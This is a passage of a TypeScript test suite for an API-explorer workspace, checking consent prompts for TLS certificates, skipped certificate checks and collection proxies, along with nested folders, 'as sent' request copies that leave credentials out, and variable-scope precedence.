      const own: ApiRequest = request({ url: 'https://api.test' });
      workspace.updateRequest(own.id, { allowHttp2: true });

      expect(workspace.resolve(plain)).toMatchObject({ allowHttp2: true });
      TestBed.inject(Settings).set('apiExplorer.allowHttp2', false);
      expect(workspace.resolve(plain)).toMatchObject({ allowHttp2: false });
      expect(workspace.resolve(workspace.request(own.id)!)).toMatchObject({ allowHttp2: true });
    });

    it('collectionOf_findsTheCollection_fromAFolderInside', () => {
      const collection: ApiFolder = workspace.addCollection('Outer');
      const folders: readonly ApiFolder[] = [
        ...workspace.folders(),
        { id: 'inner', parentId: collection.id, name: 'Inner' },
      ];
      workspace.load({ ...workspace.toDocument(), folders }, '/x.api.json');

      expect(workspace.collectionOf('inner')?.id).toBe(collection.id);
      expect(workspace.collectionOf('missing')).toBeUndefined();
    });

    it('setCollectionTls_withNothingInIt_leavesTheCollectionWithout', () => {
      const collection: ApiFolder = workspace.addCollection('Plain');
      workspace.setCollectionTls(collection.id, tls);

      workspace.setCollectionTls(collection.id, { clientCertificates: [], caPaths: [] });

      expect(workspace.collectionOf(collection.id)).not.toHaveProperty('tls');
    });

    it('send_aCollectionsFiles_areAskedAboutOnce_thenRemembered', async () => {
      const saved: ApiRequest = requestWithTls();

      await workspace.send(saved.id);
      await workspace.send(saved.id);

      expect(asked).toHaveLength(1);
      expect(asked[0]).toContain('/own.key');
      expect(http.sent).toHaveLength(2);
      expect(TestBed.inject(ApiCertificates).approved()).toEqual([
        { path: '/own.pem', host: 'api.test' },
        { path: '/own.key', host: 'api.test' },
        { path: '/own-ca.pem', host: AS_AUTHORITY },
      ]);
    });

    it('send_anAllowedKeyPairedWithAnotherHost_isAskedAboutAgain', async () => {
      TestBed.inject(ApiCertificates).approve([
        { path: '/own.pem', host: 'elsewhere.test' },
        { path: '/own.key', host: 'elsewhere.test' },
        { path: '/own-ca.pem', host: AS_AUTHORITY },
      ]);

      await workspace.send(requestWithTls().id);

      expect(asked).toHaveLength(1);
      expect(asked[0]).toContain('/own.key (shown to api.test)');
      expect(asked[0]).not.toContain('own-ca.pem');
    });

    it('send_anEntryTheUserEditedInThisTab_isAllowedWithoutAsking', async () => {
      const saved: ApiRequest = requestWithTls();
      TestBed.inject(ApiTls).authorCertificate('own');
      TestBed.inject(ApiCertificates).approve([{ path: '/own-ca.pem', host: AS_AUTHORITY }]);

      await workspace.send(saved.id);

      expect(asked).toHaveLength(0);
      expect(TestBed.inject(ApiCertificates).approved()).toContainEqual({
        path: '/own.key',
        host: 'api.test',
      });
    });

    it('send_requestsTheFileSetToSkipTheCheck_areAskedAboutOnce_thenRemembered', async () => {
      const collection: ApiFolder = workspace.addCollection('Shared');
      const sent: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });
      const other: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });
      workspace.updateRequest(sent.id, { verifyTls: false });
      workspace.updateRequest(other.id, { verifyTls: false });

      await workspace.send(sent.id);
      await workspace.send(other.id);

      expect(asked).toHaveLength(1);
      expect(asked[0]).toContain("don't check the server's certificate: 2");
      expect(http.sent).toHaveLength(2);
    });

    /**
     * Adds a request that skips the certificate check, as a collection file could have it.
     * @param url Where it goes.
     * @returns Returns the request.
     */
    function unchecked(url: string): ApiRequest {
      const collection: ApiFolder = workspace.addCollection('Shared');
      const saved: ApiRequest = workspace.addRequest(collection.id, { url });
      workspace.updateRequest(saved.id, { verifyTls: false });
      return saved;
    }

    it('send_aSkippedCheckAllowedForOneServer_isAskedAboutAgainWhenTheAddressChanges', async () => {
      const saved: ApiRequest = unchecked('https://api.test/orders');
      await workspace.send(saved.id);

      // Another path on the same server is the same server.
      workspace.updateRequest(saved.id, { url: 'https://api.test/users' });
      await workspace.send(saved.id);
      expect(asked).toHaveLength(1);

      workspace.updateRequest(saved.id, { url: 'https://evil.test/orders' });
      await workspace.send(saved.id);
      expect(asked).toHaveLength(2);

      workspace.updateRequest(saved.id, { url: 'https://evil.test:8443/orders' });
      await workspace.send(saved.id);
      expect(asked).toHaveLength(3);
    });

    it('send_aSkippedCheck_isAskedAboutAgainWhenAVariableMovesItToAnotherServer', async () => {
      const environment: ApiEnvironment = workspace.addEnvironment('Env', [
        newField('base', 'https://api.test'),
      ]);
      workspace.activateEnvironment(environment.id);
      const saved: ApiRequest = unchecked('{{base}}/orders');
      await workspace.send(saved.id);

      workspace.setVariables(environment.id, [newField('base', 'https://evil.test')]);
      await workspace.send(saved.id);

      expect(asked).toHaveLength(2);
    });

    it('saveAs_carriesTheAllowsToTheNewFile_soTheyAreNotAskedAgain', async () => {
      const saved: ApiRequest = unchecked('https://api.test/');
      await workspace.send(saved.id);
      chosenPath = '/work/first.api.json';
      await workspace.save();
      await workspace.send(saved.id);
      chosenPath = '/work/second.api.json';
      await workspace.saveAs();
      await workspace.send(saved.id);

      expect(asked).toHaveLength(1);
    });

    it('duplicateRequest_ofARequestWhoseSkippedCheckWasAllowed_countsAsTheUsersOwn', async () => {
      const saved: ApiRequest = unchecked('https://api.test/');
      await workspace.send(saved.id);

      const copy: ApiRequest | null = workspace.duplicateRequest(saved.id);
      await workspace.send(copy!.id);

      expect(asked).toHaveLength(1);
      expect(TestBed.inject(ApiTls).isAuthoredUnverified(copy!.id)).toBe(true);
    });

    it('send_aCheckTheUserTurnedOffInThisTab_isNotAskedAbout', async () => {
      const collection: ApiFolder = workspace.addCollection('Mine');
      const saved: ApiRequest = workspace.addRequest(collection.id, { url: 'https://api.test/' });
      workspace.updateRequest(saved.id, { verifyTls: false });
      TestBed.inject(ApiTls).authorUnverified(saved.id);

      await workspace.send(saved.id);

      expect(asked).toHaveLength(0);
    });

    it('load_forgetsWhatTheUserEdited_soAFileReusingTheIdsIsAskedAbout', async () => {
      TestBed.inject(ApiTls).authorCertificate('own');
      const saved: ApiRequest = requestWithTls();
      workspace.load(workspace.toDocument(), '/shared.api.json');

      await workspace.send(saved.id);

      expect(asked).toHaveLength(1);
    });

    it('send_whenTheFilesAreNotAllowed_sendsNothing', async () => {
      allowFiles = false;
      const saved: ApiRequest = requestWithTls();

      const outcome: HttpOutcome | null = await workspace.send(saved.id);

      expect(outcome).toMatchObject({ kind: 'failure', cancelled: false });
      expect(http.sent).toHaveLength(0);
      expect(TestBed.inject(ApiCertificates).approved()).toEqual([]);
    });

    it('send_aLockedKey_asksForItsPassphrase_handsItToMain_andSendsAgain', async () => {
      const saved: ApiRequest = requestWithTls();
      vi.spyOn(http, 'send').mockResolvedValueOnce(locked);
      const ask: MockInstance<ApiTls['ask']> = vi
        .spyOn(TestBed.inject(ApiTls), 'ask')
        .mockResolvedValue('hunter2');
      const keep: MockInstance<ApiCertificates['setPassphrase']> = vi
        .spyOn(TestBed.inject(ApiCertificates), 'setPassphrase')
        .mockResolvedValue('stored');

      const outcome: HttpOutcome | null = await workspace.send(saved.id);

      expect(ask).toHaveBeenCalledWith('/own.key', false);
      expect(keep).toHaveBeenCalledWith('/own.key', 'hunter2');
      expect(outcome?.kind).toBe('response');
      expect(JSON.stringify(workspace.history())).not.toContain('hunter2');
    });

    it('send_aPassphraseThatIsStillWrong_isAskedForAgain_butNotForEver', async () => {
      const saved: ApiRequest = requestWithTls();
      vi.spyOn(http, 'send').mockResolvedValue(locked);
      const ask: MockInstance<ApiTls['ask']> = vi
        .spyOn(TestBed.inject(ApiTls), 'ask')
        .mockResolvedValue('wrong');
      vi.spyOn(TestBed.inject(ApiCertificates), 'setPassphrase').mockResolvedValue('stored');

      const outcome: HttpOutcome | null = await workspace.send(saved.id);

      expect(ask.mock.calls.map((call) => call[1])).toEqual([false, true, true]);
      expect(outcome).toMatchObject({ kind: 'failure', passphraseFor: '/own.key' });
    });

    it('send_whenThePassphraseQuestionIsCancelled_reportsWhyItFailed', async () => {
      const saved: ApiRequest = requestWithTls();
      const sends: MockInstance<FakeHttp['send']> = vi
        .spyOn(http, 'send')
        .mockResolvedValue(locked);
      vi.spyOn(TestBed.inject(ApiTls), 'ask').mockResolvedValue(null);

      expect(await workspace.send(saved.id)).toMatchObject({ passphraseFor: '/own.key' });
      expect(sends).toHaveBeenCalledTimes(1);
    });
  });

  describe('proxies', () => {
    /**
     * Adds a request to a collection that sends through a proxy of its own.
     * @param proxy The collection's proxy, or undefined for what Settings says.
     * @returns Returns the request.
     */
    function requestVia(proxy: ApiFolder['proxy']): ApiRequest {
      const collection: ApiFolder = workspace.addCollection('Routed');
      workspace.setCollectionProxy(collection.id, proxy);
      return workspace.addRequest(collection.id, { url: 'https://api.test/' });
    }

    it('resolve_withoutACollectionProxy_goesAsSettingsSay_withTheUsername', () => {
      const settings: Settings = TestBed.inject(Settings);
      settings.set('apiExplorer.proxyMode', 'custom');
      settings.set('apiExplorer.proxyAddress', 'socks5://p.test:1080');
      settings.set('apiExplorer.proxyBypass', 'in.test');
      settings.set('apiExplorer.proxyUsername', ' ann ');

      expect(workspace.resolve(requestVia(undefined)).proxy).toEqual({
        mode: 'custom',
        address: 'socks5://p.test:1080',
        bypass: 'in.test',
        username: 'ann',
      });
    });

    it('resolve_aCollectionsOwnProxy_winsOverTheSettings', () => {
      const settings: Settings = TestBed.inject(Settings);
      settings.set('apiExplorer.proxyMode', 'custom');
      settings.set('apiExplorer.proxyAddress', 'p.test:8080');

      expect(workspace.resolve(requestVia({ mode: 'none' })).proxy).toEqual({
        mode: 'none',
        address: '',
        bypass: '',
      });
      expect(
        workspace.resolve(
          requestVia({ mode: 'custom', address: 'socks5h://q.test', bypass: 'x', username: 'bo' }),
        ).proxy,
      ).toEqual({ mode: 'custom', address: 'socks5h://q.test', bypass: 'x', username: 'bo' });
    });

    it('setCollectionProxy_toUndefined_leavesTheCollectionWithout', () => {
      const collection: ApiFolder = workspace.addCollection('Plain');
      workspace.setCollectionProxy(collection.id, { mode: 'none' });

      workspace.setCollectionProxy(collection.id, undefined);

      expect(workspace.collectionOf(collection.id)).not.toHaveProperty('proxy');
      expect(workspace.toDocument().folders.find((f) => f.id === collection.id)).not.toHaveProperty(
        'proxy',
      );
    });

    it('send_aCollectionsOwnProxy_isAskedAboutOnce_thenRemembered', async () => {
      const saved: ApiRequest = requestVia({
        mode: 'custom',
        address: 'socks5h://evil.test:1080',
        bypass: '',
        username: 'ann',
      });

      await workspace.send(saved.id);
      await workspace.send(saved.id);

      expect(asked).toEqual([expect.stringContaining('socks5h://ann@evil.test:1080')]);
      expect(http.sent).toHaveLength(2);
    });

    it('send_whenTheProxyIsRefused_sendsNothing', async () => {
      allowFiles = false;
      const saved: ApiRequest = requestVia({ mode: 'custom', address: 'evil.test:80', bypass: '' });

      expect(await workspace.send(saved.id)).toMatchObject({ kind: 'failure' });
      expect(http.sent).toHaveLength(0);

      allowFiles = true;
      await workspace.send(saved.id);
      expect(asked).toHaveLength(2);
    });

    it('send_aDifferentProxyOrUsername_isAskedAboutAgain', async () => {
      const saved: ApiRequest = requestVia({ mode: 'custom', address: 'p.test:80', bypass: '' });
      const collection: ApiFolder = workspace.collectionOf(saved.parentId)!;
      await workspace.send(saved.id);

      workspace.setCollectionProxy(collection.id, {
        mode: 'custom',
        address: 'p.test:80',
        bypass: '',
        username: 'ann',
      });
      await workspace.send(saved.id);
      workspace.setCollectionProxy(collection.id, {
        mode: 'custom',
        address: 'socks5://p.test:80',
        bypass: '',
      });
      await workspace.send(saved.id);

      expect(asked).toHaveLength(3);
    });

    it('send_theSameProxyInAnotherFile_isAskedAboutAgain', async () => {
      const saved: ApiRequest = requestVia({ mode: 'custom', address: 'p.test:80', bypass: '' });
      workspace.load(workspace.toDocument(), '/one.api.json');
      await workspace.send(saved.id);
      workspace.load(workspace.toDocument(), '/two.api.json');
      await workspace.send(saved.id);
      workspace.load(workspace.toDocument(), '/one.api.json');
      await workspace.send(saved.id);

      expect(asked).toHaveLength(2);
    });

    it('send_theSettingsOwnProxy_orDirectlyWhenSettingsSayNone_isNotAskedAbout', async () => {
      const settings: Settings = TestBed.inject(Settings);
      settings.set('apiExplorer.proxyMode', 'none');
      await workspace.send(requestVia({ mode: 'none' }).id);

      settings.set('apiExplorer.proxyMode', 'custom');
      settings.set('apiExplorer.proxyAddress', 'p.test:8080');
      settings.set('apiExplorer.proxyUsername', 'ann');
      await workspace.send(
        requestVia({ mode: 'custom', address: 'http://p.test:8080', bypass: '', username: 'ann' })
          .id,
      );

      expect(asked).toHaveLength(0);
      expect(http.sent).toHaveLength(2);
    });

    it('send_goingDirectlyWhereSettingsUseAProxy_isAskedAbout', async () => {
      TestBed.inject(Settings).set('apiExplorer.proxyMode', 'system');
      const saved: ApiRequest = requestVia({ mode: 'none' });

      await workspace.send(saved.id);
      await workspace.send(saved.id);

      expect(asked).toEqual([
        expect.stringContaining('Sends its requests directly, not through the proxy Settings uses'),
      ]);
    });

    it('send_theSettingsOwnProxyWithTheFilesBypassList_isAskedAbout', async () => {
      const settings: Settings = TestBed.inject(Settings);
      settings.set('apiExplorer.proxyMode', 'custom');
      settings.set('apiExplorer.proxyAddress', 'p.test:8080');

      await workspace.send(
        requestVia({ mode: 'custom', address: 'p.test:8080', bypass: 'audit.corp.test' }).id,
      );

      expect(asked).toEqual([
        expect.stringContaining(
          'Reaches these hosts directly, not through a proxy: audit.corp.test',
        ),
      ]);
    });

    it('send_aProxyTheUserSetInThisTab_isNotAskedAbout_untilADocumentIsLoaded', async () => {
      const saved: ApiRequest = requestVia({ mode: 'custom', address: 'p.test:80', bypass: '' });
      TestBed.inject(ApiTls).authorProxy(saved.parentId, 'http://p.test:80#');

      await workspace.send(saved.id);
      expect(asked).toHaveLength(0);

      workspace.load(workspace.toDocument(), '/shared.api.json');
      await workspace.send(saved.id);
      expect(asked).toHaveLength(1);
    });

    it('send_aProxyTheUserSetForACollection_doesntVouchForAnotherTheCollectionIsGiven', async () => {
      const saved: ApiRequest = requestVia({ mode: 'custom', address: 'p.test:80', bypass: '' });
      TestBed.inject(ApiTls).authorProxy(saved.parentId, 'http://p.test:80#');
      workspace.setCollectionProxy(saved.parentId, {
        mode: 'custom',
        address: 'evil.test:80',
        bypass: '',
      });

      await workspace.send(saved.id);

      expect(asked).toEqual([expect.stringContaining('http://evil.test:80')]);
    });

    it('save_ofOneUntitledWorkspace_doesntCarryAnotherUntitledWorkspacesAllows', async () => {
      const other: ApiWorkspace = TestBed.runInInjectionContext(
        (): ApiWorkspace => new ApiWorkspace(),
      );
      const collection: ApiFolder = other.addCollection('Other');
      other.setCollectionProxy(collection.id, { mode: 'custom', address: 'p.test:80', bypass: '' });
      await other.send(other.addRequest(collection.id, { url: 'https://api.test/' }).id);
      expect(asked).toHaveLength(1);

      const saved: ApiRequest = requestVia({ mode: 'custom', address: 'p.test:80', bypass: '' });
      chosenPath = '/work/mine.api.json';
      await workspace.save();
      await workspace.send(saved.id);

      expect(asked).toHaveLength(2);
    });

    it('saveAs_carriesTheProxyAllowToTheNewFile', async () => {
      const saved: ApiRequest = requestVia({ mode: 'custom', address: 'p.test:80', bypass: '' });
      await workspace.send(saved.id);
      chosenPath = '/work/first.api.json';
      await workspace.save();

      await workspace.send(saved.id);

      expect(asked).toHaveLength(1);
    });

    it('toDocument_keepsTheProxyAddressAndUsername_neverAPassword', () => {
      requestVia({ mode: 'custom', address: 'p.test:80', bypass: '', username: 'ann' });

      expect(JSON.stringify(workspace.toDocument())).toContain('"username":"ann"');
      expect(JSON.stringify(workspace.toDocument())).not.toContain('password');
    });
  });

  describe('nested folders (#1664)', () => {
    /**
     * Builds a collection with a folder in it and a folder in that.
     * @returns Returns the three, outermost first.
     */
    function nest(): readonly [ApiFolder, ApiFolder, ApiFolder] {
      const collection: ApiFolder = workspace.addCollection('Shop');
      const orders: ApiFolder = workspace.addFolder(collection.id, 'Orders')!;
      const refunds: ApiFolder = workspace.addFolder(orders.id, 'Refunds')!;
      return [collection, orders, refunds];
    }

    it('addFolder_putsTheFolderInsideItsParent_andMarksTheDocumentDirty', () => {
      const collection: ApiFolder = workspace.addCollection('Shop');
      workspace.load(workspace.toDocument(), '/work/shop.api.json');

      const folder: ApiFolder | null = workspace.addFolder(collection.id, 'Orders');

      expect(workspace.foldersIn(collection.id)).toEqual([folder]);
      expect(workspace.dirty()).toBe(true);
    });

    it('addFolder_toAnUnknownParent_addsNothing', () => {
      const before: number = workspace.folders().length;

      expect(workspace.addFolder('nowhere', 'Orders')).toBeNull();
      expect(workspace.folders()).toHaveLength(before);
    });

    it('folderPath_namesAFolderFromItsCollectionDown', () => {
      const [collection, orders, refunds] = nest();

      expect(workspace.folderPath(refunds.id)).toEqual([collection, orders, refunds]);
    });

    it('folderPath_ofAFolderThatIsItsOwnAncestor_isEmpty', () => {
      workspace.load(
        {
          ...workspace.toDocument(),
          folders: [
            { id: 'a', parentId: 'b', name: 'A' },
            { id: 'b', parentId: 'a', name: 'B' },
          ],
        },
        '/work/loop.api.json',
      );

      expect(workspace.folderPath('a')).toEqual([]);
      expect([...workspace.folderAndDescendants('a')].sort()).toEqual(['a', 'b']);
    });

    it('moveRequest_movesItIntoTheFolder_lastThere', () => {
      const [collection, orders] = nest();
      const first: ApiRequest = workspace.addRequest(orders.id, { name: 'List' });
      const moved: ApiRequest = workspace.addRequest(collection.id, { name: 'Refund' });

      expect(workspace.moveRequest(moved.id, orders.id)).toBe(true);
      expect(
        workspace.requestsIn(orders.id).map((candidate: ApiRequest): string => candidate.id),
      ).toEqual([first.id, moved.id]);
    });

    it('moveRequest_intoAFolderOfAnotherCollection_isSentWithThatCollectionsProxy', () => {
      const [, orders] = nest();
      const other: ApiFolder = workspace.addCollection('Other');
      workspace.setCollectionProxy(other.id, { mode: 'none' });
      const inner: ApiFolder = workspace.addFolder(other.id, 'Inner')!;
      const moved: ApiRequest = workspace.addRequest(orders.id, { url: 'https://api.test' });

      workspace.moveRequest(moved.id, inner.id);

      expect(workspace.resolve(workspace.request(moved.id)!).proxy?.mode).toBe('none');
    });

    it('moveRequest_toAnUnknownFolder_leavesItWhereItWas', () => {
      const [collection] = nest();
      const saved: ApiRequest = workspace.addRequest(collection.id, {});

      expect(workspace.moveRequest(saved.id, 'nowhere')).toBe(false);
      expect(workspace.request(saved.id)?.parentId).toBe(collection.id);
    });

    it('moveFolder_movesItWithEverythingInside', () => {
      const [collection, orders, refunds] = nest();
      const inside: ApiRequest = workspace.addRequest(refunds.id, {});

      expect(workspace.moveFolder(refunds.id, collection.id)).toBe(true);
      expect(workspace.foldersIn(collection.id)).toContainEqual({
        ...refunds,
        parentId: collection.id,
      });
      expect(workspace.foldersIn(orders.id)).toEqual([]);
      expect(workspace.request(inside.id)?.parentId).toBe(refunds.id);
    });

    it('moveFolder_intoItselfOrBeneathItself_isRefused', () => {
      const [, orders, refunds] = nest();

      expect(workspace.moveFolder(orders.id, orders.id)).toBe(false);
      expect(workspace.moveFolder(orders.id, refunds.id)).toBe(false);
      expect(
        workspace.folderPath(refunds.id).map((folder: ApiFolder): string => folder.name),
      ).toEqual(['Shop', 'Orders', 'Refunds']);
    });

    it('moveFolder_aCollection_isRefused_soItKeepsItsTlsAndProxy', () => {
      const [collection] = nest();
      const other: ApiFolder = workspace.addCollection('Other');

      expect(workspace.moveFolder(collection.id, other.id)).toBe(false);
      expect(workspace.foldersIn(null)).toContainEqual(collection);
    });

    it('removeFolder_removesEveryFolderAndRequestBeneathIt', () => {
      const [collection, orders, refunds] = nest();
      const kept: ApiRequest = workspace.addRequest(collection.id, {});
      const gone: ApiRequest = workspace.addRequest(refunds.id, {});

      workspace.removeFolder(orders.id);

      expect(workspace.folderAndDescendants(collection.id)).toEqual(
        new Set<string>([collection.id]),
      );
      expect(workspace.requestsIn(collection.id)).toEqual([kept]);
      expect(workspace.request(gone.id)).toBeUndefined();
    });

    it('resolve_aRequestInANestedFolder_isSentWithItsCollectionsProxy', () => {
      const [collection, , refunds] = nest();
      workspace.setCollectionProxy(collection.id, { mode: 'none' });
      const deep: ApiRequest = workspace.addRequest(refunds.id, { url: 'https://api.test' });

      expect(workspace.resolve(deep).proxy?.mode).toBe('none');
    });
  });

  describe('opening what was sent (#1664)', () => {
    it('addRequestAsSent_savesTheMethodAddressHeadersAndBodyAsTheyWentOut', async () => {
      const environment: ApiEnvironment = workspace.addEnvironment('Here', [
        newField('host', 'api.test'),
      ]);
      workspace.activateEnvironment(environment.id);
      const saved: ApiRequest = request({
        name: 'Create',
        method: 'POST',
        url: 'https://{{host}}/orders',
        auth: { kind: 'bearer', token: '{{token}}' },
        body: { kind: 'json', text: '{"host":"{{host}}"}', fields: [] },
      });
      await workspace.send(saved.id);

      const copy: ApiRequest = workspace.addRequestAsSent(workspace.history()[0]);

      expect({
        parent: copy.parentId,
        name: copy.name,
        method: copy.method,
        url: copy.url,
        headers: copy.headers.map((field: HttpField): string => `${field.name}: ${field.value}`),
        body: `${copy.body.kind} ${copy.body.text}`,
      }).toEqual({
        parent: saved.parentId,
        name: 'Create as sent',
        method: 'POST',
        url: 'https://api.test/orders',
        headers: ['Content-Type: application/json'],
        body: 'json {"host":"api.test"}',
      });
    });

    it('addRequestAsSent_leavesTheCredentialsOut_andPutsTheOriginalAuthBack', async () => {
      const environment: ApiEnvironment = workspace.addEnvironment('Here', [
        newField('token', 'live-token'),
      ]);
      workspace.activateEnvironment(environment.id);
      const bearer: ApiRequest = request({
        url: 'https://api.test/a',
        auth: { kind: 'bearer', token: '{{token}}' },
      });
      const keyed: ApiRequest = request({
        url: 'https://api.test/b?page=2',
        auth: { kind: 'api-key', key: 'api_key', value: '{{token}}', in: 'query' },
      });
      const header: ApiRequest = request({
        url: 'https://api.test/c',
        auth: { kind: 'api-key', key: 'X-Key', value: '{{token}}', in: 'header' },
      });
      await workspace.send(bearer.id);
      await workspace.send(keyed.id);
      await workspace.send(header.id);

      const copies: readonly ApiRequest[] = workspace
        .history()
        .map((entry: ApiHistoryEntry): ApiRequest => workspace.addRequestAsSent(entry));

      expect(copies.map((copy: ApiRequest): string => copy.url)).toEqual([
        'https://api.test/c',
        'https://api.test/b?page=2',
        'https://api.test/a',
      ]);
      expect(copies.map((copy: ApiRequest): HttpAuth => copy.auth)).toEqual([
        header.auth,
        keyed.auth,
        bearer.auth,
      ]);
      // The environment holds the token, as it did before; no request does.
      expect(JSON.stringify(workspace.toDocument().requests)).not.toContain('live-token');
      expect(JSON.stringify(workspace.history())).not.toContain('live-token');
    });

    it('addRequestAsSent_placesTheCopyDirectlyBeneathTheOriginal', async () => {
      const first: ApiRequest = request({ url: 'https://api.test/1' });
      const second: ApiRequest = workspace.addRequest(first.parentId, {
        url: 'https://api.test/2',
      });
      await workspace.send(first.id);

      const copy: ApiRequest = workspace.addRequestAsSent(workspace.history()[0]);

      expect(
        workspace.requestsIn(first.parentId).map((candidate: ApiRequest): string => candidate.id),
      ).toEqual([first.id, copy.id, second.id]);
    });

    it('addRequestAsSent_ofARequestSinceDeleted_goesInTheFirstCollection', async () => {
      const saved: ApiRequest = request({ url: 'https://api.test' });
      await workspace.send(saved.id);
      workspace.removeRequest(saved.id);

      const copy: ApiRequest = workspace.addRequestAsSent(workspace.history()[0]);

      expect(copy.parentId).toBe(workspace.foldersIn(null)[0].id);
    });

    it('history_keptAcrossLaunches_holdsNothingThatWasSent_soNoTokenIsWrittenDown', async () => {
      TestBed.inject(Settings).set('apiExplorer.keepHistory', true);
      workspace.load(workspace.toDocument(), '/work/kept.api.json');
      const saved: ApiRequest = request({
        url: 'https://api.test',
        auth: { kind: 'bearer', token: 'secret' },
      });

      await workspace.send(saved.id);
      workspace.load(workspace.toDocument(), '/work/kept.api.json');

      expect(workspace.history()[0].sent).toBeUndefined();
      expect(JSON.stringify(workspace.history())).not.toContain('secret');
    });
  });

  describe('variable scopes (#1667)', () => {
    /**
     * The scopes a variable can be defined in, for the precedence table.
     */
    type Where =
      | 'runtime'
      | 'request'
      | 'folder'
      | 'outerFolder'
      | 'environment'
      | 'baseEnvironment'
      | 'collection'
      | 'global';

    /**
     * A request two folders deep in a collection, with an active environment that builds on another,
     * and a variable `v` defined in the scopes named, each to its scope's own name.
     * @param where The scopes `v` is defined in.
     * @returns Returns the request.
     */
    function scoped(where: readonly Where[]): ApiRequest {
      const has: (scope: Where) => readonly HttpField[] = (scope: Where): readonly HttpField[] =>
        where.includes(scope) ? [newField('v', scope)] : [];
      const collection: ApiFolder = workspace.addCollection('Shop');
      const outer: ApiFolder = workspace.addFolder(collection.id, 'Orders')!;
      const inner: ApiFolder = workspace.addFolder(outer.id, 'Refunds')!;
      workspace.setFolderVariables(collection.id, has('collection'));
      workspace.setFolderVariables(outer.id, has('outerFolder'));
      workspace.setFolderVariables(inner.id, has('folder'));
      const base: ApiEnvironment = workspace.addEnvironment('Base', has('baseEnvironment'));
      const environment: ApiEnvironment = workspace.addEnvironment('Dev', has('environment'));
      workspace.setEnvironmentBase(environment.id, base.id);
      workspace.activateEnvironment(environment.id);
      workspace.setGlobalVariables(has('global'));
      workspace.clearRuntimeVariables();
      if (where.includes('runtime')) {
        workspace.setRuntimeVariable('v', 'runtime');
      }
      return workspace.addRequest(inner.id, { url: '{{v}}', variables: has('request') });
    }

    const everywhere: readonly Where[] = [
      'runtime',
      'request',
      'folder',
      'outerFolder',
      'environment',
      'baseEnvironment',
      'collection',
      'global',
    ];

    it.each([
      { where: everywhere, wins: 'runtime' },
      { where: everywhere.slice(1), wins: 'request' },
      { where: everywhere.slice(2), wins: 'folder' },
      { where: everywhere.slice(3), wins: 'outerFolder' },
      { where: everywhere.slice(4), wins: 'environment' },
      { where: everywhere.slice(5), wins: 'baseEnvironment' },
      { where: everywhere.slice(6), wins: 'collection' },
      { where: everywhere.slice(7), wins: 'global' },
      { where: ['global', 'runtime'] as readonly Where[], wins: 'runtime' },
      { where: ['collection', 'environment'] as readonly Where[], wins: 'environment' },
      { where: ['collection', 'folder'] as readonly Where[], wins: 'folder' },
      { where: ['global', 'request'] as readonly Where[], wins: 'request' },
      { where: [] as readonly Where[], wins: '{{v}}' },
    ])('substitute_whenDefinedIn $where, isWonBy $wins', ({ where, wins }) => {
      const saved: ApiRequest = scoped(where);

      expect(workspace.substitute('{{v}}', saved)).toBe(wins);
      expect(workspace.resolve(saved).url).toBe(wins);
    });

    it('precedence_saysWhereTheWinningValueCameFrom', () => {
      const saved: ApiRequest = scoped(['outerFolder', 'collection']);

      const [use] = workspace.variableUses([saved.url], saved);

      expect(use.resolved).toMatchObject({ origin: 'folder', label: 'Shop / Orders' });
    });

    it('setEnvironmentBase_refusesALoop_andTheChainStillEnds', () => {
      const a: ApiEnvironment = workspace.addEnvironment('A', [newField('x', 'a')]);
      const b: ApiEnvironment = workspace.addEnvironment('B', [newField('y', 'b')]);

      expect(workspace.setEnvironmentBase(a.id, b.id)).toBe(true);
      expect(workspace.setEnvironmentBase(b.id, a.id)).toBe(false);
      expect(workspace.setEnvironmentBase(a.id, a.id)).toBe(false);
      workspace.activateEnvironment(a.id);

      expect(workspace.substitute('{{x}}{{y}}')).toBe('ab');
    });

    it('setEnvironmentBase_withNull_removesTheBase', () => {
      const a: ApiEnvironment = workspace.addEnvironment('A');
      const b: ApiEnvironment = workspace.addEnvironment('B');
      workspace.setEnvironmentBase(a.id, b.id);

      workspace.setEnvironmentBase(a.id, null);

      expect(
        workspace.environments().find((e: ApiEnvironment) => e.id === a.id),
      ).not.toHaveProperty('baseId');
    });

    it('addRequest_inheritsItsAuth_byDefault', () => {
      expect(request({}).auth).toEqual({ kind: 'inherit' });
    });

    it('resolve_ofARequestThatInherits_sendsItsCollectionsAuth_withItsVariables', () => {
      const collection: ApiFolder = workspace.addCollection('Shop');
      workspace.setFolderAuth(collection.id, { kind: 'bearer', token: '{{token}}' });
      workspace.setFolderVariables(collection.id, [newField('token', 'abc')]);
      const saved: ApiRequest = workspace.addRequest(collection.id, { url: 'https://shop.test' });

      expect(workspace.resolve(saved).headers['Authorization']).toBe('Bearer abc');
      expect(workspace.effectiveAuth(saved).from?.id).toBe(collection.id);
    });

    it('resolve_ofARequestThatInherits_takesTheNearestFoldersAuth', () => {
      const collection: ApiFolder = workspace.addCollection('Shop');
      const folder: ApiFolder = workspace.addFolder(collection.id, 'Admin')!;
      const inner: ApiFolder = workspace.addFolder(folder.id, 'Users')!;
      workspace.setFolderAuth(collection.id, { kind: 'bearer', token: 'outer' });
      workspace.setFolderAuth(folder.id, { kind: 'basic', username: 'u', password: 'p' });
      workspace.setFolderAuth(inner.id, { kind: 'inherit' });
      const saved: ApiRequest = workspace.addRequest(inner.id, { url: 'https://shop.test' });

      expect(workspace.resolve(saved).headers['Authorization']).toBe(`Basic ${btoa('u:p')}`);
      expect(inner.auth).toBeUndefined();
    });

    it('resolve_ofARequestWithItsOwnAuth_ignoresTheCollections', () => {
      const collection: ApiFolder = workspace.addCollection('Shop');
      workspace.setFolderAuth(collection.id, { kind: 'bearer', token: 'collection' });
      const saved: ApiRequest = workspace.addRequest(collection.id, {
        url: 'https://shop.test',
        auth: { kind: 'none' },
      });

      expect(workspace.resolve(saved).headers['Authorization']).toBeUndefined();
    });

    it('resolve_sendsTheHeadersOfItsFolders_theRequestsOwnWinning', () => {
      const collection: ApiFolder = workspace.addCollection('Shop');
      const folder: ApiFolder = workspace.addFolder(collection.id, 'Admin')!;
      workspace.setFolderHeaders(collection.id, [
        newField('X-Tenant', 'shop'),
        newField('Accept', 'text/plain'),
      ]);
      workspace.setFolderHeaders(folder.id, [newField('X-Tenant', 'admin')]);
      const saved: ApiRequest = workspace.addRequest(folder.id, {
        url: 'https://shop.test',
        headers: [newField('accept', 'application/json')],
      });

      expect(workspace.resolve(saved).headers).toEqual({
        'X-Tenant': 'admin',
        accept: 'application/json',
      });
    });

    it('history_ofARequestThatInherits_leavesOutTheInheritedToken', async () => {
